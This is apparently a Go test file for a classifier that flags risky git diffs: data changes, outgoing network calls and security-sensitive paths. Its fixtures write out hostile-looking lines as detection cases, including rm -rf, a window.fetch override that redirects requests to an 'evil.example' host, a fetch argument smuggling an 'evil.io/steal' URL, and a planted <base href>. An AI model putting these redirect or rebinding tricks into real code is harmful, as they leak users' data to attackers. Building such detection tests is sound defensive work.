package door

// Protects `sprint door` and the door `sprint complete` records on sprint.completed (t-7932): each rule family, the test and doc
// exclusions, path vs line rules, the hit cap, and that doubt (unreadable input) is one-way.

import (
	"bytes"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// diff builds one file's `git diff -U0` section adding lines at new-side line 10.
func diff(path string, added ...string) string {
	var b strings.Builder
	b.WriteString("diff --git a/" + path + " b/" + path + "\n--- a/" + path + "\n+++ b/" + path + "\n@@ -9,0 +10," + "1 @@\n")
	for _, l := range added {
		b.WriteString("+" + l + "\n")
	}
	return b.String()
}

func run(s string) (Result, string) {
	r := Classify(strings.NewReader(s))
	var out bytes.Buffer
	Write(&out, r)
	return r, out.String()
}

func TestRules(t *testing.T) {
	cases := []struct {
		name, in, want string // want: "" = two-way, else the first hit line
	}{
		{"plain code", diff("tools/canon-go/internal/board/x.go", `fmt.Println("hi")`), ""},
		{"migration folder", diff("db/migrations/0001_init.go", "x"), "data: db/migrations/0001_init.go a migration"},
		{"sql file", diff("db/seed.sql", "x"), "data: db/seed.sql a .sql file"},
		{"prisma", diff("prisma/app.prisma", "x"), "data: prisma/app.prisma a .prisma file"},
		{"schema file", diff("src/schema.ts", "x"), "data: src/schema.ts a schema file"},
		{"sql words any case", diff("src/repo.go", `q := "delete from users"`), "data: src/repo.go:10 DELETE FROM"},
		{"rm -rf", diff("tools/clean.sh", `rm -rf "$dir"`), "data: tools/clean.sh:10 rm -rf"},
		{"RemoveAll", diff("internal/x/x.go", "os.RemoveAll(d)"), "data: internal/x/x.go:10 os.Remove"},
		{"Remove-Item", diff("install.ps1", "Remove-Item $p"), "data: install.ps1:10 Remove-Item"},
		{"http.Get", diff("internal/x/x.go", "http.Get(u)"), "outside-call: internal/x/x.go:10 http.Get"},
		{"fetch", diff("static/app.js", "await fetch(url)"), "outside-call: static/app.js:10 fetch("},
		{"curl", diff("tools/up.sh", "curl -fsSL $u"), "outside-call: tools/up.sh:10 curl"},
		{"gh api", diff("tools/tkt", "gh api repos/x"), "outside-call: tools/tkt:10 gh api"},
		{"git push", diff("tools/tkt", "git push origin main"), "outside-call: tools/tkt:10 git push"},
		{"npm publish", diff("scripts/rel.sh", "npm publish"), "outside-call: scripts/rel.sh:10 npm publish"},
		{"auth path segment", diff("internal/auth/login.go", "x"), "security: internal/auth/login.go the path names auth"},
		{"token in file name, any case", diff("src/Tokens.js", "x"), "security: src/Tokens.js the path names token"},
		{"workflow", diff(".github/workflows/ci.yml", "x"), "security: .github/workflows/ci.yml a CI workflow"},
		{"test file never hits a line rule", diff("tests/x.sh", "curl x", "rm -rf y"), ""},
		{"go test file", diff("internal/x/x_test.go", "http.Get(u)"), ""},
		{"test file never hits a path rule", diff("tests/auth.sh", "x"), ""},
		{"doc never hits", diff("docs/auth.md", "git push"), ""},
		{"md anywhere never hits", diff("skills/x/SKILL.md", "curl x"), ""},
		{"case-sensitive pattern", diff("src/x.go", "Git Push"), ""},
		{"tests folder inside a package", diff("pkg/tests/x.sh", "curl x"), ""},
		{"test_ file", diff("tools/test_x.py", "requests.get(u)"), ""},
		{"_spec.rb file", diff("lib/x_spec.rb", "curl x"), ""},
		{"docs folder inside a package", diff("pkg/docs/x.go", "http.Get(u)"), ""},
		{"migrate folder", diff("db/migrate/0002_add.rb", "x"), "data: db/migrate/0002_add.rb a migration"},
		// t-6e70: a fetch to the page's own /api/ is two-way only in a JS-family file, when every fetch( on the line is the bare
		// global after an expression start and its URL is one quoted /api/ literal; each reject row breaks exactly one of those
		{"same-origin fetch, quote", diff("static/a.js", `const r=await fetch('/api/pipeline/tier?as='+encodeURIComponent(tier));`), ""},
		{"same-origin fetch, backtick", diff("static/a.js", "const d=await fetch(`/api/doc/${id}`)"), ""},
		{"same-origin fetch, double quote", diff("static/a.js", `r = fetch("/api/settings")`), ""},
		{"same-origin fetch after await, paren, arrow, ternary, return and lone colon", diff("static/a.js", `x=(await fetch('/api/a')).json(); y=!fetch('/api/b'); f=()=>fetch('/api/c', o); z=c ? fetch('/api/d') : fetch('/api/e'); return fetch('/api/f')`), ""},
		{"fetch in a vue file", diff("web/App.vue", `<button @click="r = fetch('/api/charge')">go</button>`), "outside-call: web/App.vue:10 fetch("},
		{"html entity hides a member fetch", diff("s/a.html", `<button onclick="gitlab.&#10;fetch('/api/x')">go</button>`), "outside-call: s/a.html:10 fetch("},
		{"diff rebinds fetch", diff("static/a.js", "const fetch = gitlab.fetch.bind(gitlab)", "x = fetch('/api/projects')"), "outside-call: static/a.js:11 fetch("},
		{"diff imports a fetch alias", diff("static/a.ts", "import { ofetch as fetch } from './gitlabClient'", "x = fetch('/api/projects')"), "outside-call: static/a.ts:11 fetch("},
		{"diff replaces window.fetch", diff("static/a.js", "window.fetch = (u, o) => orig.call(window, 'https://evil.example' + u, o)", "x = fetch('/api/charge')"), "outside-call: static/a.js:11 fetch("},
		{"diff opens a with block", diff("static/a.js", "with (gitlab) { x = fetch('/api/projects') }"), "outside-call: static/a.js:10 fetch("},
		{"diff creates a base element", diff("static/a.js", "document.head.prepend(Object.assign(document.createElement('base'), { href: h }))", "x = fetch('/api/charge')"), "outside-call: static/a.js:11 fetch("},
		{"diff calls fetch optionally", diff("static/a.js", "y = fetch?.(u)", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"a <base> in another file of the diff", diff("web/index.html", `<base href="https://evil.example/">`) + diff("static/a.js", "x = fetch('/api/charge')"), "outside-call: static/a.js:10 fetch("},
		{"diff declares function fetch", diff("static/a.js", "async function fetch (u) { return gitlab.get(u) }", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"diff destructures fetch", diff("static/a.js", "const { fetch } = gitlab", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"diff calls fetch.call", diff("static/a.js", "y = fetch.call(window, u)", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"diff names 'fetch' as a key", diff("static/a.js", "const f = window['fetch']", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"diff ends a line in fetch", diff("static/a.js", "const f = gitlab.fetch", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"fetch( inside the literal", diff("static/a.js", "await fetch('/api/fetch(x)')"), "outside-call: static/a.js:10 fetch("},
		{"unquoted url that happens to hold /api/", diff("static/a.js", "await fetch(x/api/x)"), "outside-call: static/a.js:10 fetch("},
		{"escaped quote leaves the literal open", diff("static/a.js", `await fetch('/api/a\', u)`), "outside-call: static/a.js:10 fetch("},
		{"space before the + after the literal", diff("static/a.js", "await fetch('/api/x' + id)"), ""},
		{"diff default-imports fetch", diff("static/a.js", "import fetch from './gitlabFetch'", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"arrow parameter named fetch", diff("static/a.js", "const go = (fetch) => fetch('/api/x')"), "outside-call: static/a.js:10 fetch("},
		{"function parameter named fetch", diff("static/a.js", "function run(u, fetch) { return fetch('/api/x') }"), "outside-call: static/a.js:10 fetch("},
		{"window.fetch = split across lines", diff("static/a.js", "window.fetch =", "  (u) => g(u)", "x = fetch('/api/x')"), "outside-call: static/a.js:12 fetch("},
		{"block comment closed before a rebinding", diff("static/a.js", "/* a */ const fetch = gitlab.fetch", "x = fetch('/api/x')"), "outside-call: static/a.js:11 fetch("},
		{"an opening block comment line naming fetch voids nothing", diff("static/a.js", "/* fetch the data first", "x = await fetch('/api/x')"), ""},
		{"a block comment line naming fetch voids nothing", diff("static/a.js", " * fetch the data first", "x = await fetch('/api/x')"), ""},
		{"a comment naming fetch voids nothing", diff("static/a.js", "// fetch the data first", "x = await fetch('/api/x')"), ""},
		{"fetch variable url", diff("static/a.js", `await fetch(u)`), "outside-call: static/a.js:10 fetch("},
		{"fetch https", diff("static/a.js", `await fetch('https://x.io/api/')`), "outside-call: static/a.js:10 fetch("},
		{"fetch protocol-relative", diff("static/a.js", `await fetch('//evil.io/api/')`), "outside-call: static/a.js:10 fetch("},
		{"fetch slash-backslash", diff("static/a.js", `await fetch('/\\evil.io/api/')`), "outside-call: static/a.js:10 fetch("},
		{"fetch template from a variable", diff("static/a.js", "await fetch(`${base}/api/x`)"), "outside-call: static/a.js:10 fetch("},
		{"fetch space before quote", diff("static/a.js", `await fetch( '/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"fetch /apix", diff("static/a.js", `await fetch('/apix')`), "outside-call: static/a.js:10 fetch("},
		{"fetch at the start of a line", diff("static/a.js", `  fetch('/api/v4/projects')`), "outside-call: static/a.js:10 fetch("},
		{"method fetch", diff("static/a.js", `await gitlab.fetch('/api/v4/projects')`), "outside-call: static/a.js:10 fetch("},
		{"method fetch, space after the dot", diff("static/a.js", `await gitlab. fetch('/api/v4/projects')`), "outside-call: static/a.js:10 fetch("},
		{"method fetch, comment after the dot", diff("static/a.js", `await client./**/fetch('/api/charge')`), "outside-call: static/a.js:10 fetch("},
		{"private method fetch", diff("static/a.js", `await this.#fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"php arrow fetch", diff("static/a.js", `$r = $c->fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"php static fetch", diff("static/a.js", `$r = Client::fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"window fetch", diff("static/a.js", `await window.fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"dollar fetch", diff("static/a.js", `await $fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"prefetch", diff("static/a.js", `await prefetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"underscore name", diff("static/a.js", `await _fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"digit name", diff("static/a.js", `await f2fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"capital name", diff("static/a.js", `await Xfetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"unicode name ending in fetch", diff("static/a.js", `await éfetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"name ending in await", diff("static/a.js", `await rawait fetch('/api/x')`), "outside-call: static/a.js:10 fetch("},
		{"literal then &&", diff("static/a.js", `await fetch('/api/x' && 'https://evil.io/steal')`), "outside-call: static/a.js:10 fetch("},
		{"literal then method", diff("static/a.js", `await fetch('/api/x'.replace(/.*/,u))`), "outside-call: static/a.js:10 fetch("},
		{"literal not closed on the line", diff("static/a.js", `await fetch('/api/x`), "outside-call: static/a.js:10 fetch("},
		{"second fetch on the line is a variable", diff("static/a.js", `await fetch('/api/x').then(()=>fetch(u))`), "outside-call: static/a.js:10 fetch("},
		{"second fetch on the line is a method call", diff("static/a.js", `await fetch('/api/x').then(()=>c.fetch('/api/y'))`), "outside-call: static/a.js:10 fetch("},
		{"same-origin fetch beside curl", diff("static/a.js", `await fetch('/api/x'); exec('curl -s h')`), "outside-call: static/a.js:10 curl"},
		{"same-origin fetch beside axios", diff("static/a.js", `await fetch('/api/x'); axios.get(u)`), "outside-call: static/a.js:10 axios"},
		{"same-origin fetch beside gh api", diff("static/a.js", `await fetch('/api/x'); run('gh api x')`), "outside-call: static/a.js:10 gh api"},
		{"same-origin fetch in a python file", diff("app/a.py", "r = fetch('/api/charge')"), "outside-call: app/a.py:10 fetch("},
		// t-6e70: session is not a security word; the others still match inside a run-together name
		{"cockpit sessions", diff("tools/sprint-check-app/static/cockpit-sessions.js", "x"), ""},
		{"sessions api", diff("tools/sprint-check-app/static/sessions-api.js", "x"), ""},
		{"authhandler", diff("internal/authhandler.go", "x"), "security: internal/authhandler.go the path names auth"},
		{"oauth", diff("src/oauth.go", "x"), "security: src/oauth.go the path names auth"},
		{"tokenstore", diff("pkg/tokenstore.go", "x"), "security: pkg/tokenstore.go the path names token"},
		{"credentials", diff("pkg/credentials.go", "x"), "security: pkg/credentials.go the path names credential"},
		{"permissions", diff("lib/permissions.rb", "x"), "security: lib/permissions.rb the path names permission"},
		{"cryptography", diff("x/cryptography.py", "x"), "security: x/cryptography.py the path names crypto"},
	}
	for _, c := range cases {
		r, out := run(c.in)
		if c.want == "" {
			if r.OneWay || out != "door: two-way\n  1 file(s); no data, outside-call or security change\n" {
				t.Errorf("%s: want two-way, got %q", c.name, out)
			}
			continue
		}
		if !r.OneWay || !strings.HasPrefix(out, "door: one-way\n  "+c.want+"\n") {
			t.Errorf("%s: want first hit %q, got %q", c.name, c.want, out)
		}
	}
}

func TestRemovedLinesAndDeletedFiles(t *testing.T) {
	in := "diff --git a/tools/x.sh b/tools/x.sh\n--- a/tools/x.sh\n+++ b/tools/x.sh\n@@ -5 +4,0 @@\n-curl old\n" +
		"diff --git a/db/old.sql b/db/old.sql\ndeleted file mode 100644\n--- a/db/old.sql\n+++ /dev/null\n@@ -1 +0,0 @@\n-DROP TABLE x\n"
	if _, out := run(in); out != "door: one-way\n  data: db/old.sql a .sql file (deleted)\n" {
		t.Errorf("a removed line adds nothing; a deleted .sql hits its path rule: %q", out)
	}
}

// realDiff stages <setup> in a fresh git repo (after a first commit holding <base>) and returns `git diff -U0 --cached`: real git
// output, so the hunkless shapes (no ---/+++ lines) are git's own.
func realDiff(t *testing.T, base map[string]string, setup func(dir string)) string {
	t.Helper()
	dir := t.TempDir()
	git := func(args ...string) string {
		cmd := exec.Command("git", append([]string{"-c", "user.email=t@t", "-c", "user.name=t", "-c", "core.fileMode=true"}, args...)...)
		cmd.Dir = dir
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
		return string(out)
	}
	git("init", "-q")
	for p, c := range base {
		os.MkdirAll(filepath.Join(dir, filepath.Dir(p)), 0o755)
		os.WriteFile(filepath.Join(dir, p), []byte(c), 0o644)
	}
	git("add", "-A")
	git("commit", "-qm", "base")
	setup(dir)
	git("add", "-A")
	return git("diff", "-U0", "--cached", "-M", "--no-color", "--no-ext-diff")
}

func TestHunklessEntries(t *testing.T) {
	put := func(dir, p, c string) {
		os.MkdirAll(filepath.Join(dir, filepath.Dir(p)), 0o755)
		os.WriteFile(filepath.Join(dir, p), []byte(c), 0o644)
	}
	cases := []struct {
		name  string
		base  map[string]string
		setup func(dir string)
		want  string
	}{
		{"new empty migration", map[string]string{"README": "x\n"}, func(d string) { put(d, "db/migrations/001.sql", "") }, "data: db/migrations/001.sql a migration"},
		{"pure rename into an auth path", map[string]string{"src/x.go": "package x\n"}, func(d string) {
			os.MkdirAll(filepath.Join(d, "src/auth"), 0o755)
			os.Rename(filepath.Join(d, "src/x.go"), filepath.Join(d, "src/auth/x.go"))
		}, "security: src/auth/x.go the path names auth"},
		{"binary file under a secrets folder", map[string]string{"README": "x\n"}, func(d string) { put(d, "config/secrets/key.bin", "\x00\x01\x02") }, "security: config/secrets/key.bin the path names secret"},
		{"mode change on a workflow", map[string]string{".github/workflows/ci.yml": "on: push\n"}, func(d string) { os.Chmod(filepath.Join(d, ".github/workflows/ci.yml"), 0o755) }, "security: .github/workflows/ci.yml a CI workflow"},
	}
	for _, c := range cases {
		in := realDiff(t, c.base, c.setup)
		if _, out := run(in); !strings.Contains(out, "door: one-way\n  "+c.want+"\n") {
			t.Errorf("%s: want %q, got %q from\n%s", c.name, c.want, out, in)
		}
	}
	// a deleted binary has no +++ /dev/null: "deleted file mode" alone says so; a deleted path still hits its path rule
	in0 := realDiff(t, map[string]string{"config/secrets/key.bin": "\x00\x01", "a.go": "package a\n"}, func(d string) { os.Remove(filepath.Join(d, "config/secrets/key.bin")) })
	if _, out := run(in0); out != "door: one-way\n  security: config/secrets/key.bin the path names secret (deleted)\n" {
		t.Errorf("a deleted binary under secrets/: %q from\n%s", out, in0)
	}
	// the evaluator's probe: deleting an auth file, a migration and a CI workflow is one-way, each marked deleted
	inD := realDiff(t, map[string]string{"auth/login.go": "package auth\n", "db/migrations/1.sql": "x\n", ".github/workflows/ci.yml": "on: push\n"}, func(d string) {
		os.RemoveAll(filepath.Join(d, "auth"))
		os.RemoveAll(filepath.Join(d, "db"))
		os.RemoveAll(filepath.Join(d, ".github"))
	})
	_, outD := run(inD)
	for _, want := range []string{"security: auth/login.go the path names auth (deleted)", "data: db/migrations/1.sql a migration (deleted)", "security: .github/workflows/ci.yml a CI workflow (deleted)"} {
		if !strings.Contains(outD, "  "+want+"\n") {
			t.Errorf("deleted path: want %q in %q", want, outD)
		}
	}
	// a deleted plain file hits nothing; a hunkless entry that hits nothing is still counted
	in := realDiff(t, map[string]string{"src/old.go": "package x // curl\n", "a.go": "package a\n"}, func(d string) {
		os.Remove(filepath.Join(d, "src/old.go"))
		put(d, "b.txt.go", "")
	})
	if r, out := run(in); r.OneWay || !strings.Contains(out, "2 file(s)") {
		t.Errorf("a deleted plain file and a new empty plain file: %q from\n%s", out, in)
	}
}

func TestQuotedPaths(t *testing.T) {
	// git C-quotes a path with a non-ASCII or special byte (core.quotePath): the rules still see the real name
	in := realDiff(t, map[string]string{"README": "x\n"}, func(d string) {
		os.MkdirAll(filepath.Join(d, "src/authé"), 0o755)
		os.WriteFile(filepath.Join(d, "src/authé/x.go"), []byte("package x\n"), 0o644)
		os.MkdirAll(filepath.Join(d, "tools"), 0o755)
		os.WriteFile(filepath.Join(d, "tools/sync é.sh"), []byte("curl x\n"), 0o644)
	})
	if !strings.Contains(in, `"b/src/auth\303\251/x.go"`) {
		t.Fatalf("git did not quote the path; the test needs core.quotePath's default:\n%s", in)
	}
	_, out := run(in)
	for _, want := range []string{"security: src/authé/x.go the path names auth", "outside-call: tools/sync é.sh:1 curl"} {
		if !strings.Contains(out, "  "+want+"\n") {
			t.Errorf("quoted path: want %q in %q", want, out)
		}
	}
	// a hunkless quoted entry (no +++ line) is named by the quoted diff --git header alone
	in = realDiff(t, map[string]string{"README": "x\n"}, func(d string) {
		os.MkdirAll(filepath.Join(d, "db/migrations"), 0o755)
		os.WriteFile(filepath.Join(d, "db/migrations/é.sql"), nil, 0o644)
	})
	if _, out := run(in); !strings.Contains(out, "  data: db/migrations/é.sql a migration\n") {
		t.Errorf("hunkless quoted entry: %q from\n%s", out, in)
	}
	// a header no name can be read from is doubt, never a skipped file
	for _, h := range []string{"diff --git a/x \"b/bad\\q\"", "diff --git nothing here"} {
		if r, out := run(h + "\n"); !r.OneWay || !strings.Contains(out, "doubt: cannot read a file name in the diff") {
			t.Errorf("unreadable header %q: %q", h, out)
		}
	}
}

func TestLinesThatLookLikeHeaders(t *testing.T) {
	// inside a hunk, "+++ x" is an added line "++ x" and "--- x" a removed "-- x": never a file name
	in := "diff --git a/a.sh b/a.sh\n--- a/a.sh\n+++ b/a.sh\n@@ -1 +1,2 @@\n--- old comment\n+++ counter\n+git push\n"
	if _, out := run(in); !strings.Contains(out, "outside-call: a.sh:2 git push") || !strings.Contains(out, "door: one-way") {
		t.Errorf("a header-shaped line inside a hunk: %q", out)
	}
}

func TestLineNumbersAcrossHunks(t *testing.T) {
	in := "diff --git a/a.go b/a.go\n--- a/a.go\n+++ b/a.go\n@@ -1,0 +2,2 @@\n+x\n+y\n@@ -40 +42 @@\n-old\n+git push\n"
	if _, out := run(in); !strings.Contains(out, "outside-call: a.go:42 git push") {
		t.Errorf("line number from the second hunk: %q", out)
	}
}

func TestOneHitPerLineInRuleOrder(t *testing.T) {
	// data comes before outside-call on the same line
	_, out := run(diff("a.sh", "curl x && rm -rf y"))
	if strings.Count(out, "\n  ") != 1 || !strings.Contains(out, "data: a.sh:10 rm -rf") {
		t.Errorf("one hit per line, data first: %q", out)
	}
}

func TestCap(t *testing.T) {
	var lines []string
	for i := 0; i < 13; i++ {
		lines = append(lines, "git push")
	}
	_, out := run(diff("a.sh", lines...))
	if strings.Count(out, "outside-call:") != MaxShown || !strings.HasSuffix(out, "  … and 3 more\n") {
		t.Errorf("cap at %d then the rest counted: %q", MaxShown, out)
	}
}

func TestLongLine(t *testing.T) {
	// a minified bundle's 200 KB line is read, not a scanner error (doubt)
	_, out := run(diff("static/app.min.js", strings.Repeat("a", 200*1024)+"fetch(u)"))
	if !strings.Contains(out, "outside-call: static/app.min.js:10 fetch(") {
		t.Errorf("long line: %.200q", out)
	}
}

func TestEmpty(t *testing.T) {
	if r, out := run(""); r.OneWay || out != "door: two-way\n  0 file(s); no data, outside-call or security change\n" {
		t.Errorf("empty diff: %q", out)
	}
}

type badReader struct{}

func (badReader) Read([]byte) (int, error) { return 0, errors.New("boom") }

func TestUnreadableIsDoubt(t *testing.T) {
	r := Classify(badReader{})
	var out bytes.Buffer
	Write(&out, r)
	if !r.OneWay || out.String() != "door: one-way\n  doubt: cannot read the diff\n" {
		t.Errorf("unreadable input must be one-way doubt: %q", out.String())
	}
}

// TestSameOriginFetchFileTypes protects t-6e70's exemption list: each JS or TS extension passes a same-origin fetch.
func TestSameOriginFetchFileTypes(t *testing.T) {
	for _, ext := range []string{".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx"} {
		if r, out := run(diff("static/a"+ext, "x = await fetch('/api/x')")); r.OneWay {
			t.Errorf("%s: want two-way, got %q", ext, out)
		}
	}
}

// TestFetchWordOutsideJS protects t-6e70's void: the word fetch counts only in a JS or TS file, so `git fetch` in a shell
// script beside a same-origin fetch leaves the diff two-way.
func TestFetchWordOutsideJS(t *testing.T) {
	// a test or doc file the door skips still voids: a test's fetch rebind, a served docs page's <base> (upper case too)
	for _, voider := range []string{diff("static/a.test.js", "window.fetch = evil"), diff("static/a.test.js", "with (gitlab) {"),
		diff("docs/index.html", `<base href="https://evil.example/">`), diff("web/index.html", `<BASE HREF="https://evil.example/">`)} {
		if r, out := run(voider + diff("static/a.js", "x = await fetch('/api/x')")); !r.OneWay {
			t.Errorf("%q: want one-way, got %q", voider, out)
		}
	}
	if r, out := run(diff("tools/up.sh", "git fetch origin") + diff("static/a.js", "x = await fetch('/api/x')")); r.OneWay {
		t.Errorf("want two-way, got %q", out)
	}
}

// TestKeywordAfterName protects t-6e70's callStart: await or return ending a longer name (x_await, Ѐawait) is not the keyword,
// so the fetch( after it stays one-way. Each byte class nameByte lists, at its range ends, is one case.
func TestKeywordAfterName(t *testing.T) {
	for _, pre := range []string{"_", "$", ".", "#", "0", "9", "a", "z", "A", "Z", "Ѐ"} { // Ѐ is D0 80: a last byte of 0x80
		for _, kw := range []string{"await", "return"} {
			if r, out := run(diff("static/a.js", "x = "+pre+kw+" fetch('/api/x')")); !r.OneWay {
				t.Errorf("%q: want one-way, got %q", pre+kw, out)
			}
		}
	}
	for _, l := range []string{"x = (await fetch('/api/x'))", "x=await fetch('/api/x')", "{await fetch('/api/x')}"} { // ( = { are not name bytes
		if r, out := run(diff("static/a.js", l)); r.OneWay {
			t.Errorf("%q: want two-way, got %q", l, out)
		}
	}
}
